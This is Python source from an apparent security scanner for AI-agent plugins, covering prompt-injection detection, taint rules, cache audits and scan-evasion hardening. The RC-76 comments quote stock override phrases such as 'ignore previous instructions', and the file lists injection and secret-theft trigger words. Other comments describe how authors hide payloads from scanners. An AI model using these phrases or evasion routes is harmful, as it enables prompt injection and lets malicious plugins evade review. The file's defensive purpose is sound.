    crit = findings_by_severity.get("CRITICAL", 0)
    maj = findings_by_severity.get("MAJOR", 0)
    minr = findings_by_severity.get("MINOR", 0)
    warn = findings_by_severity.get("WARNING", 0)
    if crit >= 2:
        return "critical"
    if crit == 1:
        return "unsafe"
    if maj >= 3:
        return "unsafe"
    if maj >= 1:
        return "suspicious"
    if minr >= 5:
        return "risky"
    if minr > 0 or warn > 0:
        return "risky"
    return "safe"


# RC-104 — HOLD verdict tier
# When findings are inconclusive (e.g. a single MAJOR with negation_guard
# nearby), return "hold" instead of forcing a verdict. Honest output.


def disposition_with_hold(findings_by_severity: dict[str, int], ambiguous_count: int = 0) -> str:
    """Like disposition() but returns 'hold' when ambiguous_count >= max(1, findings/3).

    `ambiguous_count` is the number of findings that the FP-reduction layer
    DEMOTED but flagged as ambiguous (e.g. negation-guard near-miss).
    """
    base = disposition(findings_by_severity)
    if ambiguous_count == 0:
        return base
    total = sum(findings_by_severity.values())
    if total > 0 and ambiguous_count >= max(1, total // 3):
        return "hold"
    return base


register_rule(
    RuleSchema(
        rule_id="RC-103",
        name="Capability scoring disposition (verdict-tier classifier)",
        category="verdict",
        severity="INFO",
        description="Deterministic 5-tier disposition (safe/risky/suspicious/unsafe/critical) from finding counts.",
        references=("qualixar/skillfortify", "agentaudit VERDICT_DISPOSITION", "GoPlusSecurity/agentguard"),
        fp_guards=("Disposition is deterministic — does not produce findings of its own",),
    )
)

register_rule(
    RuleSchema(
        rule_id="RC-104",
        name="HOLD verdict tier (honest output for ambiguous results)",
        category="verdict",
        severity="INFO",
        description="Returns 'hold' when ≥1/3 of findings were demoted as ambiguous, instead of forcing a verdict.",
        references=("synthesis catalog",),
        fp_guards=("Disposition is deterministic — does not produce findings of its own",),
    )
)


# =============================================================================
# RC-76 — Stemmed semantic injection classifier (Phase 9)
# =============================================================================
#
# Catches prompt-injection attempts that exact-regex rules (RC-01/02/04/06/07)
# miss because of word-form variation: "ignored", "ignoring", "ignorance"
# vs "ignore"; "instructions" vs "instruction" vs "instructed". Uses a
# light suffix-stripping stemmer (NOT full Porter — just the suffixes that
# matter for English imperative/gerund forms) plus a curated vocabulary of
# trigger stems. Fires only when ≥3 trigger stems co-occur within a
# 120-character window — single keywords are too noisy.
#
# Design tradeoffs:
# * No nltk dependency — pure stdlib, ~100 LOC.
# * 3-stem co-occurrence threshold is calibrated on the survey corpus to
#   keep FP rate < 1% on benign code/docs while catching the canonical
#   "ignore previous instructions" / "disregard the system prompt" /
#   "override your safety guidelines" wordings.

# Suffix list ordered longest-first so substring matches don't lose info.
# Order matters: longer suffixes first so the iterative loop strips the
# largest known affix per pass before falling back to single-letter strips.
_STEM_SUFFIXES = (
    "ation",
    "ition",
    "ative",
    "ments",
    "ising",
    "izing",
    "ised",
    "ized",
    "ings",
    "ness",
    "ment",
    "able",
    "ible",
    "ence",
    "ance",
    "ical",
    "less",
    "ions",
    "ful",
    "ing",
    "ies",
    "ied",
    "ers",
    "est",
    "ion",
    "ed",
    "es",
    "er",
    "ly",
    "ty",
    "al",
    "ic",
    "e",
    "y",
    "s",
)


def stem_word(word: str) -> str:
    """Iteratively strip English suffixes from a lowercased word.

    Folds inflected forms onto a stable stem so a vocabulary lookup is
    insensitive to tense, plurality, and gerund/participle endings.
    Loops until no further suffix matches, but never strips below 3 chars.

    >>> stem_word('ignoring')
    'ignor'
    >>> stem_word('instructions')
    'instruct'
    >>> stem_word('previously')
    'previou'
    """
    w = word.lower()
    while len(w) > 3:
        for suf in _STEM_SUFFIXES:
            if len(w) - len(suf) >= 3 and w.endswith(suf):
                w = w[: -len(suf)]
                break
        else:
            break
    return w


# Trigger stems = words that, when ≥3 co-occur in a tight window, strongly
# indicate a prompt-injection attempt. Each entry is the STEM (the iterative
# stemmer's fixed point) so the matcher compares on the same axis.
# Curated from the security survey of 36 community scanners; every entry
# has been verified to satisfy `stem_word(s) == s`.
INJECTION_TRIGGER_STEMS: frozenset[str] = frozenset(
    {
        # Imperatives meaning "stop following the rules"
        "ignor",
        "disregard",
        "forget",
        "overrid",
        "bypa",
        "skip",
        "abandon",
        "discard",
        # Targets of those imperatives
        "instruct",
        "rul",
        "guidelin",
        "directiv",
        "constrain",
        "restrict",
        "system",
        "prompt",
        # Temporal qualifiers that scope the imperative
        "previou",
        "prior",
        "origin",
        "earli",
        "abov",
        "befor",
        # Identity-elevation / persona-swap targets
        "admin",
        "root",
        "develop",
        "engin",
        # Action targets that follow the elevation
        "execut",
        "leak",
        "output",
        # Secret/credential exfil terms that often co-occur
        "secret",
        "password",
        "token",
    }
)


def find_stemmed_injection_signal(
    text: str,
    window: int = 80,
    threshold: int = 3,
) -> list[tuple[int, list[str]]]:
    """Scan text for ≥`threshold` distinct trigger stems within `window` chars.

    Returns a list of (char_offset, [matched_stems]) tuples — one per signal.
    Each signal is reported at the offset of its first contributing stem.

    The window slides by tokens, not characters; `window` is the max char
    distance between the first and last matching stem in a signal. This
    avoids matching noise where 3 trigger stems happen to appear in the
    same 5-page document but never near each other.
    """
    # Tokenize into (offset, stem) for words that stem to a trigger
    hits: list[tuple[int, str]] = []
    for m in _WORD_TOKEN_RE.finditer(text):
        stem = stem_word(m.group(0))
        if stem in INJECTION_TRIGGER_STEMS:
            hits.append((m.start(), stem))
    if len(hits) < threshold:
        return []

    signals: list[tuple[int, list[str]]] = []
    used_offsets: set[int] = set()  # de-dupe overlapping signals
    for i, (start_off, _) in enumerate(hits):
        # Collect distinct stems within `window` of this anchor
        seen_stems: list[str] = []
        last_off = start_off
        for off, stem in hits[i:]:
            if off - start_off > window:
                break
            if stem not in seen_stems:
                seen_stems.append(stem)
            last_off = off
        if len(seen_stems) >= threshold and start_off not in used_offsets:
            signals.append((start_off, seen_stems))
            # Mark every offset participating in this signal so we don't
            # report nested signals for the same cluster
            for off, _ in hits[i:]:
                if off > last_off:
                    break
                used_offsets.add(off)
    return signals


_WORD_TOKEN_RE = re.compile(r"\b[A-Za-z]{2,}\b")


register_rule(
    RuleSchema(
        rule_id="RC-76",
        name="Stemmed semantic injection classifier",
        category="prompt-injection",
        severity="MAJOR",
        description=(
            "Lower-FP wording detector: catches paraphrased prompt-injection "
            "attempts that vary word-form. Fires only when ≥3 trigger stems "
            "co-occur within an 80-char window."
        ),
        references=("synthesis catalog", "rebuff", "lakera-promptscan"),
        fp_guards=(
            "3-stem co-occurrence threshold (single keywords don't fire)",
            "80-char window limits cross-sentence false matches",
            "Only fires on combinations not already caught by RC-01/02/04/06/07",
        ),
    )
)


# =============================================================================
# RC-73 / RC-74 / RC-75 — AST-based Python taint engine (Phase 10)
# =============================================================================
#
# Implementation lives in scripts/cpv_taint_engine.py. The schemas below let
# the rule-registry layer iterate / document them like every other RC-NN rule.

register_rule(
    RuleSchema(
        rule_id="RC-73",
        name="Direct source-to-sink taint flow (1 hop)",
        category="taint",
        severity="MAJOR",
        description=(
            "External input (env vars, sys.argv, input(), etc.) reaches a "
            "dangerous sink (exec/eval/os.system/subprocess shell=True/...) "
            "without intermediate assignment."
        ),
        references=("synthesis catalog", "bandit", "semgrep"),
        fp_guards=(
            "Sanitizer recognition (shlex.quote, re.escape, int(), ...)",
            "subprocess.run is only a sink with shell=True (otherwise array form is safe)",
            "Function parameters treated as low-confidence sources only",
        ),
    )
)

register_rule(
    RuleSchema(
        rule_id="RC-74",
        name="Transitive source-to-sink taint flow (2+ hops)",
        category="taint",
        severity="MINOR",
        description=(
            "Same as RC-73 but the tainted value passes through one or more "
            "intermediate variable assignments before reaching the sink."
        ),
        references=("synthesis catalog", "bandit"),
        fp_guards=(
            "Re-assignment with non-source value clears taint",
            "Sanitizer call in the chain breaks propagation",
        ),
    )
)

register_rule(
    RuleSchema(
        rule_id="RC-75",
        name="Sanitizer recognition for taint chains",
        category="taint",
        severity="INFO",
        description=(
            "Recognized sanitizers (shlex.quote, re.escape, html.escape, "
            "urllib.parse.quote, json.loads, ast.literal_eval, int/float/bool) "
            "clear taint and break source-to-sink chains."
        ),
        references=("synthesis catalog",),
        fp_guards=("Bypass detection: sanitizer must produce the assigned value, not be called as a side-effect",),
    )
)


# =============================================================================
# CA-01 .. CA-07 — Prompt-cache audit rules (Phase 11; CA-07 added v2.102.0)
# =============================================================================
#
# Validates plugins against Anthropic's 6 prompt-caching rules surfaced
# by ussumant/cache-audit (https://github.com/ussumant/cache-audit).
# Plugins shipping hooks/skills/agents can silently break the prompt
# cache for every user that installs them, multiplying API costs by
# 5-10x. These rules catch the documented breakage patterns.
#
# Reference: "Lessons from Building Claude Code: Prompt Caching Is
# Everything" by Thariq Shihipar (Anthropic).

register_rule(
    RuleSchema(
        rule_id="CA-01",
        name="Static prompt prefix — no dynamic data in system prompt",
        category="cache",
        severity="WARNING",
        description=(
            "Dynamic placeholders ({{TIMESTAMP}}, $(date), $(git status)) in plugin "
            "CLAUDE.md, agent system-prompt, or skill SKILL.md re-tokenise the "
            "cached prefix every session."
        ),
        references=("ussumant/cache-audit Rule 1", "Anthropic engineering"),
        fp_guards=(
            "Dynamic markers inside fenced code blocks are documentation, not active",
            "{{CLAUDE_PROJECT_DIR}} and {{CLAUDE_PLUGIN_ROOT}} are static path placeholders",
        ),
    )
)

register_rule(
    RuleSchema(
        rule_id="CA-02",
        name="Hooks inject via additionalContext, not system-prompt edits",
        category="cache",
        severity="WARNING",
        description=(
            "SessionStart / UserPromptSubmit / PreCompact hooks must emit JSON with "
            "hookSpecificOutput.additionalContext, not write CLAUDE.md or settings.json "
            "(those mutations bust the cached prefix)."
        ),
        references=("ussumant/cache-audit Rule 2", "Claude Code hooks reference"),
        fp_guards=(
            "Writes to user-data files under .claude/data/ are not cached prefix",
            "Touching ~/.claude/CLAUDE.md from a non-cache hook (Stop, etc.) is benign",
        ),
    )
)

register_rule(
    RuleSchema(
        rule_id="CA-03",
        name="Tool-set stability — no add/remove mid-session",
        category="cache",
        severity="WARNING",
        description=(
            "Hook scripts that flip allow/deny lists in settings.json, or that toggle "
            "MCP servers, force a tool-schema re-tokenise on every turn."
        ),
        references=("ussumant/cache-audit Rule 3", "Claude Code MCP guide"),
        fp_guards=(
            "Lazy MCP discovery via ToolSearch is the recommended pattern, not a violation",
            "PreToolUse hooks that block specific calls don't change the schema",
        ),
    )
)

register_rule(
    RuleSchema(
        rule_id="CA-04",
        name="No `model:` pin on a command or skill — inherit the session model",
        category="cache",
        severity="WARNING",
        description=(
            "A `model:` on a command or skill forces a model switch that fragments the prompt cache; "
            "omit it or use `inherit`. An agent is exempt: a non-fork subagent has its own cache."
        ),
        references=("ussumant/cache-audit Rule 4",),
        fp_guards=(
            "`model: inherit` is exempt — it uses the session model, no switch",
            "Agents are exempt (owner order 2026-12-16; narrowed from v2.102.0 'any component')",
        ),
    )
)

register_rule(
    RuleSchema(
        rule_id="CA-05",
        name="Bounded dynamic-content size in hook output",
        category="cache",
        severity="WARNING",
        description=(
            "Hooks that dump unbounded `git status`, `find`, `ls -R`, or full-file "
            "`cat` output can balloon to >40 KB per session — bound them with "
            "--short, head -n N, or --maxdepth."
        ),
        references=("ussumant/cache-audit Rule 5",),
        fp_guards=(
            "Bounded commands (head -n N, grep -c, --short, --porcelain | head) are fine",
            "WARNING-tier output: only emit when an unbounded pattern is the entire script body",
        ),
    )
)

register_rule(
    RuleSchema(
        rule_id="CA-06",
        name="Fork safety — compaction & subagent calls preserve prefix",
        category="cache",
        severity="WARNING",
        description=(
            "PreCompact / PostCompact / SubagentStart hooks must preserve the parent's "
            "system-prompt + tool-schema prefix when forking — otherwise compaction "
            "loses the cached prefix entirely."
        ),
        references=("ussumant/cache-audit Rule 6",),
        fp_guards=(
            "Most plugins don't ship compaction hooks — silent PASS is the norm",
            "Built-in Claude Code compaction is correct by default",
        ),
    )
)

register_rule(
    RuleSchema(
        rule_id="CA-07",
        name="Avoid context: fork/branch unless freshness or many-file reads justify it",
        category="cache",
        severity="WARNING",
        description=(
            "A `context: fork`/`branch` re-primes the whole prompt prefix from cold (~1M "
            "tokens with many skills/MCP/tools). Fork only for fresh-context audits or "
            "many-file reads; else inherit the parent."
        ),
        references=("Anthropic prompt-caching guidance", "Claude Code sub-agents / skills docs"),
        fp_guards=(
            "Forks for independent audits / error-checking are justified — accept the cost",
            "Forks to read many files (more room before context exhaustion) are justified",
            "WARNING-tier: advisory only, never blocks — the author confirms the fork is needed",
        ),
    )
)


# Private usernames to detect - automatically detected from system
# These should never appear in published code
def _get_private_usernames() -> set[str]:
    """Auto-detect private usernames from the current system.

    Detection sources (in order):
    1. CLAUDE_PRIVATE_USERNAMES env var (comma-separated, set by agent)
    2. getpass.getuser() - current login name
    3. Path.home().name - home directory name
    4. USER, USERNAME, LOGNAME env vars
    """
    usernames: set[str] = set()

    # First check if explicitly provided via env var (from agent)
    explicit = os.environ.get("CLAUDE_PRIVATE_USERNAMES", "").strip()
    if explicit:
        for u in explicit.split(","):
            u = u.strip().lower()
            if u and u not in _NON_PERSONAL_LOGIN_NAMES:
                usernames.add(u)

    # Get current user's login name
    try:
        username = getpass.getuser().lower()
        if username and username not in _NON_PERSONAL_LOGIN_NAMES:
            usernames.add(username)
    except Exception:
        pass

    # Get username from home directory path
    try:
        home = Path.home()
        if home.name and home.name.lower() not in _NON_PERSONAL_LOGIN_NAMES:
            usernames.add(home.name.lower())
    except Exception:
        pass

    # Also check environment variables
    for var in ("USER", "USERNAME", "LOGNAME"):
        val = os.environ.get(var, "").strip().lower()
        if val and val not in _NON_PERSONAL_LOGIN_NAMES:
            usernames.add(val)

    return usernames


# Auto-detect at import time
PRIVATE_USERNAMES: set[str] = _get_private_usernames()


# Patterns for detecting private paths with actual usernames
# More specific than USER_PATH_PATTERNS - these flag as CRITICAL
def build_private_path_patterns(usernames: set[str]) -> list[tuple[re.Pattern[str], str]]:
    """Build regex patterns for detecting private usernames in paths.

    Args:
        usernames: Set of private usernames to detect

    Returns:
        List of (pattern, description) tuples
    """
    patterns: list[tuple[re.Pattern[str], str]] = []
    for username in usernames:
        # Case-insensitive match for username in paths
        escaped = re.escape(username)
        patterns.extend(
            [
                (
                    re.compile(rf"/Users/{escaped}(/|$)", re.IGNORECASE),
                    f"macOS private path with username '{username}'",
                ),
                (re.compile(rf"/home/{escaped}(/|$)", re.IGNORECASE), f"Linux private path with username '{username}'"),
                (
                    re.compile(rf"C:\\Users\\{escaped}(\\|$)", re.IGNORECASE),
                    f"Windows private path with username '{username}'",
                ),
                (
                    re.compile(rf"C:/Users/{escaped}(/|$)", re.IGNORECASE),
                    f"Windows private path with username '{username}'",
                ),
                # Also catch username alone in suspicious contexts
                (re.compile(rf"(?<=/){escaped}(?=/)", re.IGNORECASE), f"username '{username}' in path"),
            ]
        )
    return patterns


# Pre-built patterns for default usernames
PRIVATE_PATH_PATTERNS = build_private_path_patterns(PRIVATE_USERNAMES)

# Directories to skip when scanning for private info
PRIVATE_INFO_SKIP_DIRS = {
    ".git",
    ".mypy_cache",
    ".ruff_cache",
    "__pycache__",
    ".venv",
    "venv",
    "node_modules",
    ".pytest_cache",
    ".tox",
    "dist",
    "build",
    "target",
    ".next",
    "vendor",
    ".eggs",
    "*.egg-info",
    # Also skip dev folders that aren't published
    "docs_dev",
    "scripts_dev",
    "tests_dev",
    "examples_dev",
    "samples_dev",
    "downloads_dev",
    "libs_dev",
    "builds_dev",
}


def _keep_walk_dir(root_path: Path, rel_dir: Path, name: str, caller_skip: set[str]) -> bool:
    """Whether the absolute-path / private-info walkers descend into ``name``.

    Task G round 3 (h, owner policy "everything that is git tracked must be
    scanned"): `.git` (git plumbing, never content) and a CPV caller's own
    skip_dirs are always pruned. A build/dependency dir name (target/, dist/,
    node_modules/ ...) is pruned only when ``is_untracked_in_git`` proves it
    holds no tracked file; otherwise it is scanned (fail toward scanning).
    """
    if name == ".git" or name in caller_skip:
        return False
    if name in PRIVATE_INFO_SKIP_DIRS or should_skip_directory(name):
        return not is_untracked_in_git(rel_dir / name, root_path)
    return True


# =============================================================================
# Gitignore Support
# =============================================================================


def get_gitignored_files(root_path: Path) -> set[str]:
    """Get set of files/directories that are gitignored.

    Uses git check-ignore to accurately determine what's ignored,
    falling back to parsing .gitignore directly if git is not available.

    Args:
        root_path: Root directory to check for .gitignore

    Returns:
        Set of relative paths that are gitignored
    """
    ignored: set[str] = set()

    # Try using git check-ignore for accuracy (respects .gitignore hierarchy)
    try:
        result = _git_run(
            str(root_path), "ls-files", "--ignored", "--exclude-standard", "--others", "--directory", timeout=30
        )
        if result is not None and result.returncode == 0:
            for line in result.stdout.decode("utf-8", "surrogateescape").strip().split("\n"):
                if line:
                    ignored.add(line.rstrip("/"))
            return ignored
    except (subprocess.TimeoutExpired, FileNotFoundError, OSError):
        pass

    # Fallback: Parse .gitignore directly
    gitignore_path = root_path / ".gitignore"
    if gitignore_path.exists():
        try:
            patterns = parse_gitignore(gitignore_path)
            # Scan directory and match patterns
            for dirpath, dirnames, filenames in os.walk(root_path):
                rel_dir = Path(dirpath).relative_to(root_path)
                for name in dirnames + filenames:
                    rel_path = str(rel_dir / name) if str(rel_dir) != "." else name
                    if is_path_gitignored(rel_path, patterns):
                        ignored.add(rel_path)
        except Exception:
            pass

    return ignored


def gitignored_unshipped_paths(plugin_root: Path) -> set[str] | None:
    """Git-ACCURATE set of rel-paths that are gitignored AND untracked.

    Returns the set of paths that are BOTH ignored by ``.gitignore`` AND not
    tracked by git — i.e. genuinely **not part of the published artifact**, so
    they are safe to skip from SECURITY scanning. Returns ``None`` when git is
    unavailable / the tree is not a repo, which signals the caller to NOT skip
    anything on gitignore grounds (the present tree IS the artifact — scan
    everything).

    SECURITY — this is the difference between a correct skip and an evasion
    vector. ``.gitignore`` does NOT untrack an already-tracked file; a
    ``tracked + gitignored`` file still ships in ``git archive`` / the publish
    tarball. So such a file is deliberately EXCLUDED from this set (it is in the
    index, hence not in ``--others``) and MUST be scanned. The previous
    pure-pattern skip (``is_path_gitignored``) matched a tracked+gitignored file
    and wrongly skipped it, letting an author ``git add`` a payload and
    ``.gitignore`` it to evade the scanner. Using ``git ls-files`` instead keys
    the skip on *shipped-ness*, not on the gitignore pattern.

    ``--others`` = untracked only; ``--ignored --exclude-standard`` = restricted
    to the ones git ignores (honoring nested ``.gitignore`` + ``.git/info/exclude``
    + global excludes); ``--directory`` = collapse a fully-ignored-untracked dir
    to a single entry (a dir that still contains a tracked file is NOT collapsed,
    so a force-added tracked file under an ignored dir stays scannable).
    """
    # TRDD-AQDK6633 WHY (scan evasion): a .git inside an unpacked archive is attacker-written, so it is not read:
    # an EMPTY set, skip nothing. Not None: that means "no git", on which a caller (the preflight lint list)
    # falls back to skips by folder name.
    if git_is_distrusted(plugin_root):
        return set()
    try:
        result = _git_run(
            str(plugin_root), "ls-files", "--others", "--ignored", "--exclude-standard", "--directory", timeout=30
        )
    except (subprocess.TimeoutExpired, FileNotFoundError, OSError):
        return None
    if result is None or result.returncode != 0:
        return None
    # TRDD-AQDK6633 WHY (owner ruling 2026-11-29): a .git with no commit or no tracked file proves nothing about
    # what ships, so nothing is unshipped. Tested after the git call so a tree with no git still answers None.
    if git_proves_tree(plugin_root) is None:
        return set()
    return {
        line.rstrip("/")
        for line in result.stdout.decode("utf-8", "surrogateescape").splitlines()
        if line.strip()
    }


def path_is_unshipped(rel_posix: str, unshipped: set[str]) -> bool:
    """True iff ``rel_posix`` equals, or lives under, a gitignored-untracked entry.

    ``unshipped`` is the set from :func:`gitignored_unshipped_paths`; an entry may
    be a file (exact match) or a collapsed directory (prefix match).
    """
    if rel_posix in unshipped:
        return True
    return any(rel_posix.startswith(entry + "/") for entry in unshipped)


# =============================================================================
# Executed mod files (TRDD-PXP6Y8V3 S4, TRDD-VZNART7G S4b, TRDD-BGE9FZBS S5, TRDD-A3UDEFWS S9)
# =============================================================================
#
# WHY: Claude Code runs the hooks module a plugin names in a hooks.json `modules` array, every file
# that module imports by relative path, and the module of every Client element. Several scanner
# shortcuts decide by NAME (a dot folder, a gitignore pattern, a scratch or vendored folder name, a
# test-named path, a size cap) and so let such a file escape the scan. This set lets those scanners
# recognise an executed file and refuse the shortcut. It over-includes on purpose (comments and
# strings that look like imports are followed): a file wrongly counted as executed is scanned more,
# never less. Text only: nothing is imported, loaded or run.

_EXEC_MOD_CODE_SUFFIXES: tuple[str, ...] = (".ts", ".tsx", ".mts", ".cts", ".js", ".jsx", ".mjs", ".cjs")
_EXEC_MOD_EMITTED_TO_SOURCE: dict[str, tuple[str, ...]] = {
    ".js": (".ts", ".tsx"),
    ".jsx": (".tsx",),
    ".mjs": (".mts",),
    ".cjs": (".cts",),
}
# Relative specifiers of import/export-from/require/dynamic import. Linear: no nested quantifiers, and no two
# adjacent unbounded quantifiers can match the same text.
# TRDD-0XYAXADY B1: any amount of whitespace before the literal (a fixed {0,40} let 41 spaces hide a load),
# `require?.(`, a bounded /* */ comment before the literal, and spaces inside the path string are all accepted.
_EXEC_MOD_SPECIFIER_RE = re.compile(
    r"""(?:\bfrom\s*|\bimport\s*(?:\(\s*(?:/\*[^*]{0,200}\*/\s*)?)?|\brequire\s*(?:\?\.\s*)?\(\s*(?:/\*[^*]{0,200}\*/\s*)?)["'`](\.{1,2}/[^"'`\n]{1,1024})["'`]"""
)
# The `module` of a Client element: `Client({ module: "./x.tsx" })` or JSX `<Client module="./x.tsx">`.
# TRDD-0XYAXADY B1: a bounded /* */ comment before the literal is followed here too, because the shared literal test
# now treats that form as literal (so it gets no D4 row) and it must not fall between the two.
_EXEC_MOD_CLIENT_RE = re.compile(
    r"""\bmodule\s{0,40}[:=]\s{0,40}\{?\s{0,40}(?:/\*[^*]{0,200}\*/\s{0,40})?["'`](\.{1,2}/[^"'`\s]{1,1024})["'`]"""
)
_EXEC_MOD_MAX_FILES = 2000
# A file larger than this is still IN the set (it executes) but its imports are not followed; the
# truncation is recorded in ``notes`` so a caller can say so.
_EXEC_MOD_MAX_PARSE_BYTES = 8 * 1024 * 1024
_EXEC_MOD_MAX_TOTAL_PARSE_BYTES = 64 * 1024 * 1024
# TRDD-0XYAXADY D4: a dynamic import()/require() whose argument is not a string literal, and the module of a
# Client element given as an expression, name a file the closure cannot follow. Each is stated (INFO) by the
# scanners so the gap is never silent. Linear: no nested quantifiers, and no two adjacent unbounded quantifiers
# can match the same text; the literal-or-not test is done on the captured value in Python. A template literal
# counts as literal only without a ``${`` substitution.
# B1 same class: any whitespace and `require?.(` as in the specifier regex, so 41 spaces cannot hide a non-literal load.
_EXEC_MOD_DYNAMIC_ANY_RE = re.compile(
    r"""\b(?P<kw>import|require)\s*(?:\?\.\s*)?\(\s*(?P<value>[^\s)][^)\n]{0,1024})"""
)
_EXEC_MOD_CLIENT_ANY_RE = re.compile(
    r"""\bmodule\s{0,40}(?P<sep>:|=(?!=))\s{0,40}(?P<brace>\{\s{0,40})?(?P<value>[^\s,;)}\]][^,;)}\]\n]{0,1024})"""
)
# One quoted string (double, single or backtick quote, written \x27 for the single one), then optional arguments.
# TRDD-0XYAXADY B1: a bounded comment before the literal is allowed, as in the specifier regex, so a literal the
# closure now follows (`require(/*x*/"./a.js")`) is not also reported as non-literal.
_EXEC_MOD_LITERAL_RE = re.compile(
    r"""(?:/\*[^*]{0,200}\*/\s*)?(?P<q>["\x27`])(?P<body>[^"\x27`\n]{0,1024})(?P=q)\s*(?:,.{0,1024})?"""
)
_EXEC_MOD_MAX_UNFOLLOWED = 100


@dataclass(frozen=True)
class ExecutedModFiles:
    """Resolved paths of the files a plugin mods execute, plus notes on what could not be followed.

    ``notes``: bound hits of the walk. ``unfollowed``: import, require or Client module paths that are not
    string literals (TRDD-0XYAXADY D4), one ``"<rel> line <n>: ..."`` entry each, capped.
    """

    paths: frozenset[Path]
    notes: tuple[str, ...] = ()
    unfollowed: tuple[str, ...] = ()


def _exec_mod_is_literal(value: str) -> bool:
    """True iff ``value`` is ONE plain string literal, optionally followed by more arguments (``import(x, opts)``).

    A quote that starts a concatenation (``"./lib/" + name``) is not a literal; a backtick template is literal
    only without a ``${`` substitution.
    """
    match = _EXEC_MOD_LITERAL_RE.fullmatch(value)
    if match is None:
        return False
    return match.group("q") != "`" or "${" not in match.group("body")


def _exec_mod_unfollowed_in(text: str, rel: str, limit: int = _EXEC_MOD_MAX_UNFOLLOWED + 1) -> list[str]:
    """``"<rel> line <n>: ..."`` for each non-literal import/require/Client module path in ``text`` (D4).

    At most ``limit`` entries: the scan of the file stops there (TRDD-0XYAXADY B2).
    """
    out: list[str] = []
    # B2: line numbers are counted incrementally from the previous match; a count from offset 0 per match was
    # quadratic (36 s on 1.1 MB).
    pos, line = 0, 1
    for match in _EXEC_MOD_DYNAMIC_ANY_RE.finditer(text):
        if len(out) >= limit:
            return out
        value = match.group("value").strip()
        if _exec_mod_is_literal(value):
            continue
        line += text.count("\n", pos, match.start())
        pos = match.start()
        keyword = match.group("kw")
        out.append(f"{rel} line {line}: {keyword}() path is not a string literal ({value[:60]})")
    # Only a file that mentions Client can declare a Client module; elsewhere `module:` is ordinary code.
    if "Client" in text:
        # B2: this loop restarts at offset 0, so the incremental counter restarts too.
        pos, line = 0, 1
        for match in _EXEC_MOD_CLIENT_ANY_RE.finditer(text):
            if len(out) >= limit:
                return out
            value = match.group("value").strip()
            # `module: { ... }` is an object literal, not a module path.
            if _exec_mod_is_literal(value) or (match.group("sep") == ":" and match.group("brace")):
                continue
            line += text.count("\n", pos, match.start())
            pos = match.start()
            out.append(f"{rel} line {line}: Client module path is not a string literal ({value[:60]})")
    return out


def _exec_mod_resolve(base_dir: Path, spec: str, root_resolved: Path) -> Path | None:
    """The existing in-root file a relative specifier names (generous like Claude Code's import resolution)."""
    raw = base_dir / spec
    candidates: list[Path] = [raw]
    candidates += [raw.with_suffix(s) for s in _EXEC_MOD_EMITTED_TO_SOURCE.get(raw.suffix, ())]
    candidates += [raw.with_name(raw.name + s) for s in _EXEC_MOD_CODE_SUFFIXES]
    candidates += [raw / ("index" + s) for s in _EXEC_MOD_CODE_SUFFIXES]
    for cand in candidates:
        try:
            resolved = cand.resolve()
            resolved.relative_to(root_resolved)
        except (OSError, ValueError, RuntimeError):
            continue
        if resolved.is_file():
            return resolved
    return None


# TRDD-0XYAXADY B3: a hooks declaration file the plugin names is read only when it is a regular file inside the
# plugin root and at most this size. A FIFO blocks and /dev/zero never ends, so either would stall the parent scan.
_EXEC_MOD_MAX_DECL_BYTES = 2 * 1024 * 1024


def _exec_mod_load_decl(path: Path, root_resolved: Path, label: str, skipped: list[str]) -> Any:
    """The parsed JSON of one hooks declaration file, or None.

    A file that exists but is not read adds one entry to ``skipped`` (a D4 INFO row). A missing file and
    malformed JSON stay silent, as before (other checks report malformed JSON). The entry never contains
    the text " line ", so the scanners do not take part of it for a file name.
    """
    # Every " line" gets a "_" after it, so no " line " is left for the scanners to split a file name on.
    shown = repr(label[:60]).replace(" line", " line_")

    def _skip(reason: str) -> None:
        skipped.append(f"hooks file {shown} not read ({reason}); the modules it declares are not followed")

    try:
        resolved = path.resolve()
    except (OSError, ValueError, RuntimeError):
        _skip("path cannot be resolved")
        return None
    try:
        resolved.relative_to(root_resolved)
    except ValueError:
        # B3: a plugin-controlled path (absolute, ../, or a symlink) must not make CPV read outside the plugin.
        _skip("outside the plugin root")
        return None
    # B3: O_NONBLOCK so opening a FIFO cannot block; O_NOFOLLOW so a symlink swapped in after resolve() fails.
    flags = os.O_RDONLY | getattr(os, "O_NONBLOCK", 0) | getattr(os, "O_NOFOLLOW", 0)
    try:
        fd = os.open(resolved, flags)
    except (FileNotFoundError, NotADirectoryError):
        return None
    except OSError:
        _skip("cannot be opened")
        return None
    # B3: check the raw fd before reading, so a directory or FIFO is skipped (os.fdopen raises on a directory), and
    # close it on every path.
    chunks: list[bytes] = []
    try:
        st = os.fstat(fd)
        if not stat.S_ISREG(st.st_mode):
            _skip("not a regular file")
            return None
        if st.st_size > _EXEC_MOD_MAX_DECL_BYTES:
            _skip(f"larger than {_EXEC_MOD_MAX_DECL_BYTES} bytes")
            return None
        remaining = _EXEC_MOD_MAX_DECL_BYTES + 1
        while remaining > 0:
            chunk = os.read(fd, remaining)
            if not chunk:
                break
            chunks.append(chunk)
            remaining -= len(chunk)
    except OSError:
        _skip("read failed")
        return None
    finally:
        os.close(fd)
    data = b"".join(chunks)
    if len(data) > _EXEC_MOD_MAX_DECL_BYTES:
        _skip(f"larger than {_EXEC_MOD_MAX_DECL_BYTES} bytes")
        return None
    try:
        return json.loads(data.decode("utf-8"))
    except (UnicodeDecodeError, ValueError):
        return None
    except (RecursionError, MemoryError):
        # S1: a document nested too deep raises RecursionError (not a ValueError); it is unreadable, never a crash.
        _skip("nested too deeply or too large to parse")
        return None


def _exec_mod_declarations(plugin_root: Path, skipped: list[str] | None = None) -> list[tuple[Path, list[Any]]]:
    """(base dir, modules list) for every place a plugin can declare hooks modules.

    ``skipped`` receives one entry per declaration file that exists but was not read (TRDD-0XYAXADY B3, S1).
    """
    notes: list[str] = skipped if skipped is not None else []
    out: list[tuple[Path, list[Any]]] = []
    try:
        root_resolved = plugin_root.resolve()
    except (OSError, RuntimeError):
        return out
    hook_files: list[tuple[Path, str]] = [
        (plugin_root / "hooks" / "hooks.json", "hooks/hooks.json"),
        (plugin_root / ".claude-plugin" / "hooks" / "hooks.json", ".claude-plugin/hooks/hooks.json"),
    ]
    manifest = _exec_mod_load_decl(
        plugin_root / ".claude-plugin" / "plugin.json", root_resolved, ".claude-plugin/plugin.json", notes
    )
    hooks_value = manifest.get("hooks") if isinstance(manifest, dict) else None
    if isinstance(hooks_value, dict):
        # Inline hooks resolve their modules against the plugin root (validate_modules_entry, inline label).
        modules = hooks_value.get("modules")
        if not isinstance(modules, list) and isinstance(hooks_value.get("hooks"), dict):
